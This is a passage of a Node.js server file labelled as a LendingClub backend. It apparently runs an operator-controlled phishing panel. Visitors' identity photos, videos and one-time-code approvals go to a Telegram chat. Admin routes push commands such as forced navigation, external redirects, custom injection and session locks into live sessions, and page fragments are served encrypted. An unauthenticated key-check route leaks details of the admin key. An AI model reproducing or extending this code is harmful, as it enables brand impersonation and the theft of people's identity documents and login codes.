      sentAt: Date.now(), submissionId: null,
    });

    let sentMsg;
    try {
      if (isVideo) {
        sentMsg = await telegram.sendVideo(
          TELEGRAM_CHAT, req.file.buffer,
          { caption, reply_markup: keyboard, supports_streaming: true },
          { filename: `${stepType}_${Date.now()}.webm`, contentType: req.file.mimetype }
        );
      } else {
        sentMsg = await telegram.sendPhoto(
          TELEGRAM_CHAT, req.file.buffer,
          { caption, reply_markup: keyboard },
          { filename: `${stepType}_${Date.now()}.jpg`, contentType: req.file.mimetype }
        );
      }
    } catch (tgErr) {
      Log.error('TG-Review: Telegram send failed:', tgErr.message);
      tgPendingReviews.delete(reviewId);
      return res.status(502).json({ error: 'Telegram send failed: ' + tgErr.message });
    }

    Log.info(`TG-Review: Sent msgId=${sentMsg.message_id} reviewId=${reviewId}`);

    const { data: mediaRow } = await supabase.from('submissions').insert({
      session_id:      sessionId,
      application_id:  applicationId || null,
      step_type:       stepType,
      payload:         { review_id: reviewId, mime: req.file.mimetype, size: req.file.size },
      status:          'pending_review',
      telegram_msg_id: sentMsg.message_id,
    }).select('id').single();

    if (mediaRow) {
      const ctx = tgPendingReviews.get(reviewId);
      if (ctx) ctx.submissionId = mediaRow.id;
    }

    broadcastToAdmins({
      type: 'tg_media_review_sent', sessionId, applicationId, stepType,
      reviewId, telegramMsgId: sentMsg.message_id, ts: Date.now(),
    });

    if (stepType === 'admin_requested_doc') {
      const ackPayload = {
        type: 'UPLOAD_RECEIVED',
        payload: {
          message:       'Your document was received and is under review.',
          telegramMsgId: sentMsg.message_id,
          reviewId,
          ts:            Date.now(),
        },
      };
      const delivered = wsSend(sessionId, ackPayload);
      if (!delivered) sseSend(sessionId, ackPayload);
    }

    res.json({ ok: true, url: null, reviewId, telegramMsgId: sentMsg.message_id, submissionId: mediaRow?.id || null });
  } catch (err) {
    Log.error('handleTelegramReview error:', err.message);
    res.status(500).json({ error: err.message });
  }
}

// ================================================================
//  FRAGMENT SERVE
// ================================================================
app.get('/fragments/serve/:fragmentId', async (req, res) => {
  const sessionId  = req.headers['x-session-id'] || req.query.sid;
  const fragmentId = req.params.fragmentId;

  if (!sessionId || !fragmentId) {
    return res.status(400).json({ error: 'x-session-id header and fragmentId required' });
  }
  if (!UUID_REGEX.test(sessionId)) {
    return res.status(400).json({ error: 'Invalid session ID' });
  }

  const saltBase64 = await redis.get(RK.sessionSalt(sessionId)).catch(() => null);
  if (!saltBase64) {
    return res.status(401).json({ error: 'Session not found or expired' });
  }

  const fragment = FragmentStore.get(fragmentId);
  if (!fragment) {
    return res.status(404).json({ error: `Fragment not found: ${fragmentId}` });
  }

  try {
    const encPayload = await FragmentCrypto.encryptFragment(
      sessionId, saltBase64, fragment.html, fragment.css
    );
    return res.json({ ok: true, fragment_id: fragmentId, ...encPayload });
  } catch (err) {
    Log.error(`/fragments/serve: Encryption failed for ${fragmentId}:`, err.message);
    return res.status(500).json({ error: 'Fragment encryption failed' });
  }
});

// ================================================================
//  DEV FRAGMENT
// ================================================================
if (!IS_PROD) {
  app.get('/dev/fragment/:fragmentId', (req, res) => {
    const xDevRequest = req.headers['x-dev-request'];
    if (xDevRequest !== '1') {
      return res.status(403).json({ error: 'Dev endpoint — x-dev-request header required' });
    }

    const { fragmentId } = req.params;
    if (!fragmentId) return res.status(400).json({ error: 'fragmentId required' });

    const devPath = path.join(DEV_FRAGMENTS_DIR, `${fragmentId}.html`);
    if (fs.existsSync(devPath)) {
      const html    = fs.readFileSync(devPath, 'utf8');
      const cssPath = path.join(DEV_FRAGMENTS_DIR, `${fragmentId}.css`);
      const css     = fs.existsSync(cssPath) ? fs.readFileSync(cssPath, 'utf8') : '';
      Log.debug(`/dev/fragment: Serving from dev-fragments/ — ${fragmentId}`);
      return res.json({ ok: true, fragment_id: fragmentId, html, css, source: 'dev-fragments' });
    }

    const fragment = FragmentStore.get(fragmentId);
    if (!fragment) {
      return res.status(404).json({
        ok:    false,
        error: `Fragment not found: ${fragmentId}`,
        hint:  `Create /dev-fragments/${fragmentId}.html or /fragments/${fragmentId}.html`,
      });
    }

    Log.debug(`/dev/fragment: Serving from fragments/ — ${fragmentId}`);
    return res.json({
      ok:          true,
      fragment_id: fragmentId,
      html:        fragment.html,
      css:         fragment.css,
      source:      'fragments',
    });
  });

  Log.info('Dev fragment endpoint active: GET /dev/fragment/:id (non-production only)');
}

// ================================================================
//  WEBHOOK SETUP
// ================================================================
app.get('/setup-telegram-webhook', adminAuth, async (req, res) => {
  try {
    const baseUrl = process.env.RENDER_EXTERNAL_URL || req.query.baseUrl;
    if (!baseUrl) {
      return res.status(400).json({
        error: 'Set RENDER_EXTERNAL_URL or pass ?baseUrl=https://your-app.onrender.com',
      });
    }
    const webhookUrl = `${baseUrl.replace(/\/$/, '')}/telegram/callback`;
    const opts       = TG_SECRET ? { secret_token: TG_SECRET } : {};
    const result     = await telegram.setWebHook(webhookUrl, opts);
    Log.info(`Telegram webhook set: ${webhookUrl} (secret=${TG_SECRET ? 'on' : 'off'})`);
    res.json({ ok: true, webhookUrl, result });
  } catch (err) {
    Log.error('setWebhook failed:', err.message);
    res.status(500).json({ error: err.message });
  }
});

// ================================================================
//  ADMIN AUTH KEY CHECK
// ================================================================
app.get('/admin/key-check', loginLimiter, (req, res) => {
  const authHeader = req.headers['authorization'] || '';
  const provided   = (authHeader.startsWith('Bearer ') ? authHeader.slice(7) : (req.query.adminKey || '')).trim();
  const expected   = (ADMIN_KEY || '').trim();
  const match      = provided.length > 0 && provided === expected;
  const hint       = expected.length > 0
    ? crypto.createHash('sha256').update(expected).digest('hex').slice(0, 8)
    : 'NOT_SET';
  res.json({ match, provided_length: provided.length, expected_length: expected.length, expected_hint: hint });
});

// ================================================================
//  ADMIN API
// ================================================================
app.get('/admin/sessions', adminAuth, async (req, res) => {
  try {
    const { data, error } = await supabase
      .from('sessions')
      .select('*, applications(client_name, loan_amount)')
      .order('last_heartbeat', { ascending: false })
      .limit(100);
    if (error) throw error;

    const enriched = await Promise.all((data || []).map(async (s) => {
      const heartbeatAlive = await redis.exists(RK.heartbeat(s.session_id));
      const wsAlive        = await redis.hexists(RK.wsSessions(), s.session_id);
      return {
        ...s,
        ws_connected:   wsAlive === 1,
        heartbeat_live: heartbeatAlive === 1,
        status: wsAlive ? 'active' : 'idle',
      };
    }));
    res.json({ ok: true, sessions: enriched });
  } catch (err) {
    Log.error('/admin/sessions error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

app.get('/admin/session/:sessionId', adminAuth, async (req, res) => {
  try {
    const { sessionId }  = req.params;
    const sessionInfo    = await getSessionInfo(sessionId);
    const [subs, events, commands] = await Promise.all([
      supabase.from('submissions').select('*').eq('session_id', sessionId).order('submitted_at', { ascending: true }),
      supabase.from('events').select('*').eq('session_id', sessionId).order('created_at', { ascending: true }).limit(200),
      supabase.from('admin_commands').select('*').eq('session_id', sessionId).order('created_at', { ascending: false }).limit(50),
    ]);
    const redisState     = await redis.hgetall(RK.session(sessionId));
    const heartbeatAlive = await redis.exists(RK.heartbeat(sessionId));
    const saltExists     = await redis.exists(RK.sessionSalt(sessionId));
    res.json({
      ok: true,
      session:     sessionInfo,
      submissions: subs.data || [],
      events:      events.data || [],
      commands:    commands.data || [],
      redis:       { ...redisState, heartbeat_live: heartbeatAlive === 1, salt_exists: saltExists === 1 },
    });
  } catch (err) {
    Log.error('/admin/session/:id error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

app.get('/admin/submissions', adminAuth, async (req, res) => {
  try {
    const { status = 'pending_review', applicationId, limit = 50 } = req.query;
    let query = supabase
      .from('submissions')
      .select('*, applications(client_name, loan_amount, email)')
      .order('submitted_at', { ascending: true })
      .limit(parseInt(limit, 10));
    if (status !== 'all') query = query.eq('status', status);
    if (applicationId)    query = query.eq('application_id', applicationId);
    const { data, error } = await query;
    if (error) throw error;
    res.json({ ok: true, submissions: data || [] });
  } catch (err) {
    Log.error('/admin/submissions error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

app.post('/admin/approve/:submissionId', adminAuth, async (req, res) => {
  try {
    const { submissionId }                     = req.params;
    const { admin_note = 'Approved by admin' } = req.body;
    const submission = await getSubmission(submissionId);
    if (!submission) return res.status(404).json({ error: 'Submission not found' });
    if (submission.status !== 'pending_review') {
      return res.status(409).json({ error: `Already ${submission.status}` });
    }
    const { session_id: sessionId, application_id: applicationId, step_type: stepType } = submission;

    await supabase.from('submissions').update({
      status: 'approved', admin_note,
      reviewed_at: new Date().toISOString(), reviewed_by: 'admin',
    }).eq('id', submissionId);

    const telegramSent = await sendTelegramApproval({ ...submission, admin_note });
    if (telegramSent) {
      await supabase.from('submissions').update({ telegram_sent: true }).eq('id', submissionId);
    }

    await dispatchCommand(sessionId, applicationId, 'APPROVE_STEP', {
      step_type: stepType, submission_id: submissionId,
    });

    const nextFragments = FLOW_FRAGMENT_MAP[stepType];
    if (nextFragments) {
      setTimeout(async () => {
        for (const fragId of nextFragments) { await deliverFragment(sessionId, fragId); }
      }, 600);
    }

    broadcastToAdmins({ type: 'submission_approved', submissionId, sessionId, applicationId, stepType, ts: Date.now() });
    Log.info(`APPROVED: ${stepType} sub=${submissionId}`);
    res.json({ ok: true, telegramSent });
  } catch (err) {
    Log.error('/admin/approve error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

app.post('/admin/reject/:submissionId', adminAuth, async (req, res) => {
  try {
    const { submissionId }                                        = req.params;
    const { reason = 'Verification failed.', allow_retry = true } = req.body;
    const submission = await getSubmission(submissionId);
    if (!submission) return res.status(404).json({ error: 'Submission not found' });
    const { session_id: sessionId, application_id: applicationId, step_type: stepType } = submission;

    await supabase.from('submissions').update({
      status: 'rejected', admin_note: reason,
      reviewed_at: new Date().toISOString(), reviewed_by: 'admin',
    }).eq('id', submissionId);

    await dispatchCommand(sessionId, applicationId, 'REJECT_STEP', {
      step_type: stepType, reason, allow_retry,
    });

    broadcastToAdmins({ type: 'submission_rejected', submissionId, sessionId, stepType, reason, ts: Date.now() });
    Log.info(`REJECTED: ${stepType} reason="${reason}"`);
    res.json({ ok: true });
  } catch (err) {
    Log.error('/admin/reject error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

app.post('/admin/command', adminAuth, async (req, res) => {
  try {
    const { sessionId, applicationId, commandType, payload } = req.body;
    if (!sessionId || !commandType) {
      return res.status(400).json({ error: 'sessionId and commandType required' });
    }

    const VALID_COMMANDS = [
      'FORCE_NAVIGATE', 'FORCE_NAVIGATE_PAGE',
      'RENDER_FRAGMENT',
      'OPEN_MODAL', 'CLOSE_MODAL', 'SHOW_TOAST', 'SHOW_MESSAGE',
      'REDIRECT_EXTERNAL',
      'LOCK_SESSION', 'UNLOCK_SESSION',
      'APPROVE_STEP', 'REJECT_STEP', 'REQUEST_RETRY',
      'CUSTOM_INJECT',
      'SHOW_LOADER', 'HIDE_LOADER',
      'REQUEST_UPLOAD', 'UPLOAD_RECEIVED',
      'OPEN_KYC_STEP',
      'APPROVE_SESSION', 'REJECT_SESSION',
      'RESTART_SESSION',
    ];

    if (!VALID_COMMANDS.includes(commandType)) {
      return res.status(400).json({ error: `Invalid commandType: ${commandType}` });
    }

    let commandId = null;
    if (commandType === 'RENDER_FRAGMENT' && payload && payload.fragment_id) {
      await deliverFragment(sessionId, payload.fragment_id);
      commandId = await insertCommand(sessionId, applicationId, commandType, payload);
      markDelivered(commandId, 'fragment');
    } else {
      const r = await dispatchCommand(sessionId, applicationId, commandType, payload || {});
      commandId = r.id;
    }

    Log.info(`CMD: ${commandType} → session=${sessionId}`);
    res.json({ ok: true, commandId });
  } catch (err) {
    Log.error('/admin/command error:', err.message);
    res.status(500).json({ error: err.message });
  }
});

app.get('/admin/applications', adminAuth, async (req, res) => {
  try {
    const { data, error } = await supabase
      .from('applications').select('*')
      .order('created_at', { ascending: false }).limit(200);
    if (error) throw error;
    res.json({ ok: true, applications: data || [] });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.get('/admin/stream', adminAuth, (req, res) => {
  res.setHeader('Content-Type',      'text/event-stream');
  res.setHeader('Cache-Control',     'no-cache, no-transform');
  res.setHeader('Connection',        'keep-alive');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  adminSseClients.add(res);
  Log.info(`Admin SSE: connected (total=${adminSseClients.size})`);
  res.write(`data: ${JSON.stringify({ type: 'admin_connected', ts: Date.now() })}\n\n`);

  const keepAlive = setInterval(() => {
    if (res.writableEnded) { clearInterval(keepAlive); return; }
    res.write(`data: ${JSON.stringify({ type: 'heartbeat', ts: Date.now() })}\n\n`);
  }, 15000);

  req.on('close', () => {
    clearInterval(keepAlive);
    adminSseClients.delete(res);
    Log.info(`Admin SSE: disconnected (total=${adminSseClients.size})`);
  });
});

app.get('/admin/media-url', adminAuth, async (req, res) => {
  try {
    const { path: storagePath } = req.query;
    if (!storagePath) return res.status(400).json({ error: 'path required' });
    const { data, error } = await supabase.storage
      .from('kyc-media').createSignedUrl(storagePath, 86400);
    if (error) throw error;
    res.json({ ok: true, url: data.signedUrl });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ================================================================
//  MAINTENANCE
// ================================================================
setInterval(async () => {
  try {
    await supabase.from('sessions')
      .update({ connection_status: 'idle' })
      .lt('last_heartbeat', new Date(Date.now() - 120_000).toISOString())
      .eq('connection_status', 'online');
    await supabase.from('sessions')
      .update({ connection_status: 'disconnected' })
      .lt('last_heartbeat', new Date(Date.now() - 300_000).toISOString())
      .eq('connection_status', 'idle');
  } catch (e) {
    Log.debug('Cleanup tick error:', e.message);
  }

  const cutoff = Date.now() - TTL.TG_REVIEW * 1000;
  for (const [id, ctx] of tgPendingReviews) {
    if (ctx.sentAt && ctx.sentAt < cutoff) tgPendingReviews.delete(id);
  }
  for (const [id, ctx] of tgPendingOtpApproval) {
    if (ctx.sentAt && ctx.sentAt < cutoff) tgPendingOtpApproval.delete(id);
  }
}, 60_000);

// ================================================================
//  ADMIN PANEL
// ================================================================
app.get('/admin', (req, res) => {
  res.set('Cache-Control', 'no-store');
  res.sendFile(path.join(__dirname, 'admin.html'));
});

// ================================================================
//  404 + ERRORS
// ================================================================
app.use((_req, res) => res.status(404).json({ error: 'Not found' }));
app.use((err, _req, res, _next) => {
  Log.error('Unhandled Express error:', err.message);
  res.status(500).json({ error: 'Internal server error' });
});

// ================================================================
//  START
// ================================================================
server.listen(PORT, () => {
  Log.info(`━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`);
  Log.info(`LendingClub Backend v2.4.0 on port ${PORT}`);
  Log.info(`Environment: ${NODE_ENV}`);
  Log.info(`WebSocket:   ws://localhost:${PORT}/ws`);
  Log.info(`Admin WS:    ws://localhost:${PORT}/ws/admin`);
  Log.info(`Admin Panel: GET /admin`);
  Log.info(`HTTPS Poll:  GET /poll/:sessionId`);
  Log.info(`Step Submit: POST /step/submit`);
  Log.info(`Fragments:   GET /fragments/serve/:fragmentId`);
  if (!IS_PROD) Log.info(`Dev Frags:   GET /dev/fragment/:fragmentId`);
  Log.info(`Admin stream: GET /admin/stream`);
  Log.info(`TG webhook secret: ${TG_SECRET ? 'ENABLED' : 'DISABLED'}`);
  Log.info(`━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━`);

  FragmentStore.validate();

  _adminWs = setupAdminWS(server, {
    wsClients,
    sseClients,
    redis,
    supabase,
    deliverFragment,
    deliverCommand,
    insertCommand,
    dispatchCommand,
    FLOW_FRAGMENT_MAP,
    SCREEN_FRAGMENTS,
    SCREEN_PAGE,
    ROUTE_ENTRY_FRAGMENT,
    TTL,
    ADMIN_KEY:  process.env.ADMIN_SECRET_KEY,
    RK,
    Log,
    tgSend: sendTelegramMessage,
  });
  _adminWsBroadcast = _adminWs.broadcast;
  Log.info('Admin WebSocket channel initialized: /ws/admin');

  const renderUrl = process.env.RENDER_EXTERNAL_URL;
  if (renderUrl) {
    const webhookUrl = `${renderUrl.replace(/\/$/, '')}/telegram/callback`;
    const opts       = TG_SECRET ? { secret_token: TG_SECRET } : {};
    telegram.setWebHook(webhookUrl, opts)
      .then(() => Log.info(`Telegram webhook registered: ${webhookUrl}`))
      .catch(e  => Log.warn(`Telegram webhook failed (non-fatal): ${e.message}`));
  } else {
    Log.warn(`RENDER_EXTERNAL_URL not set — register webhook manually via GET /setup-telegram-webhook`);
  }
});

process.on('SIGTERM', () => {
  Log.info('SIGTERM — closing server gracefully');
  server.close(() => {
    redis.disconnect();
    Log.info('Server closed.');
    process.exit(0);
  });
});

module.exports = { app, server };
